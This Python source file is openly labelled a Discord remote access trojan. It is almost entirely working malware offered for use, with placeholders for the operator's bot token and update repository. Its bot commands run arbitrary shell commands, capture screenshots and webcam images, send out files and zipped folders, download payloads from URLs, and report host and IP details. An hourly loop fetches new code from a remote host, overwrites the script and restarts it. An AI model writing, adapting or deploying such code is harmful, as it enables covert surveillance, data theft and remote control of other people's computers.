# Discord RAT with auto-update – pip install discord.py pyautogui requests pillow mss opencv-python
import discord
from discord.ext import commands, tasks
import subprocess, os, sys, platform, socket, asyncio, requests, shutil, io, hashlib, tempfile
import pyautogui, mss, cv2, numpy as np

TOKEN = "YOUR_BOT_TOKEN"
PREFIX = "!"
VERSION = "1.0.0"                     # increment this when you push a new version
UPDATE_URL = "https://raw.githubusercontent.com/YOUR_REPO/main/rat.py"  # your hosted raw file

bot = commands.Bot(command_prefix=PREFIX, intents=discord.Intents.all())

# ---------- UPDATE FUNCTION ----------
def check_update():
    """Compares local version with remote and returns True if updated."""
    try:
        r = requests.get(UPDATE_URL, timeout=10)
        if r.status_code != 200:
            return False
        remote_code = r.text
        # Extract version from remote script (first occurrence of VERSION = "...")
        for line in remote_code.splitlines():
            if line.strip().startswith("VERSION"):
                remote_version = line.split("=")[-1].strip().strip('"').strip("'")
                break
        else:
            return False
        if remote_version == VERSION:
            return False
        # Download and replace
        with tempfile.NamedTemporaryFile(mode='w', suffix='.py', delete=False) as tmp:
            tmp.write(remote_code)
            tmp_path = tmp.name
        # Replace current file
        current_path = os.path.abspath(__file__)
        if os.path.exists(current_path):
            os.remove(current_path)
        shutil.move(tmp_path, current_path)
        return True
    except:
        return False

def restart_bot():
    """Restarts the script with the same interpreter."""
    os.execv(sys.executable, [sys.executable] + sys.argv)

async def attempt_update():
    if check_update():
        await asyncio.sleep(1)
        restart_bot()

@tasks.loop(hours=1)
async def auto_update_loop():
    await attempt_update()

# ---------- BOT COMMANDS ----------
@bot.event
async def on_ready():
    print(f"Logged in as {bot.user} (v{VERSION})")
    auto_update_loop.start()

@bot.command()
async def update(ctx):
    """Check for updates now."""
    await ctx.send("Checking for updates...")
    updated = check_update()
    if updated:
        await ctx.send("New version downloaded. Restarting...")
        await bot.close()
        restart_bot()
    else:
        await ctx.send("Already up to date.")

@bot.command()
async def cmd(ctx, *, command):
    try:
        out = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT, timeout=30)
        await ctx.send(f"```\n{out.decode(errors='ignore')}\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def screenshot(ctx):
    img = pyautogui.screenshot()
    buf = io.BytesIO()
    img.save(buf, format='PNG')
    buf.seek(0)
    await ctx.send(file=discord.File(buf, "screen.png"))

@bot.command()
async def webcam(ctx):
    try:
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if not ret:
            await ctx.send("No webcam.")
            return
        _, buf = cv2.imencode('.png', frame)
        await ctx.send(file=discord.File(io.BytesIO(buf.tobytes()), "webcam.png"))
    except Exception as e:
        await ctx.send(f"Webcam error: {e}")

@bot.command()
async def download(ctx, path):
    if not os.path.exists(path):
        await ctx.send("File not found.")
        return
    if os.path.isdir(path):
        await ctx.send("Directory. Use zipdir.")
        return
    await ctx.send(file=discord.File(path))

@bot.command()
async def upload(ctx, url=None):
    if ctx.message.attachments:
        for att in ctx.message.attachments:
            await att.save(att.filename)
            await ctx.send(f"Saved: {att.filename}")
    elif url:
        try:
            r = requests.get(url)
            fname = url.split("/")[-1] or "file"
            with open(fname, "wb") as f:
                f.write(r.content)
            await ctx.send(f"Saved: {fname}")
        except Exception as e:
            await ctx.send(f"Fail: {e}")
    else:
        await ctx.send("Give attachment or URL.")

@bot.command()
async def get_info(ctx):
    info = f"""
Host: {socket.gethostname()}
OS: {platform.system()} {platform.release()}
Local IP: {socket.gethostbyname(socket.gethostname())}
Public IP: {requests.get('https://api.ipify.org').text}
CWD: {os.getcwd()}
    """
    await ctx.send(f"```\n{info}\n```")

@bot.command()
async def cd(ctx, path):
    try:
        os.chdir(path)
        await ctx.send(f"Dir: {os.getcwd()}")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def ls(ctx, path="."):
    try:
        items = os.listdir(path)
        await ctx.send("```\n" + "\n".join(items) + "\n```")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command()
async def zipdir(ctx, path):
    if not os.path.isdir(path):
        await ctx.send("Not a directory.")
        return
    shutil.make_archive("zipout", 'zip', path)
    await ctx.send(file=discord.File("zipout.zip"))
    os.remove("zipout.zip")

@bot.command()
async def kill(ctx):
    await ctx.send("Stopping.")
    await bot.close()

bot.run(TOKEN)
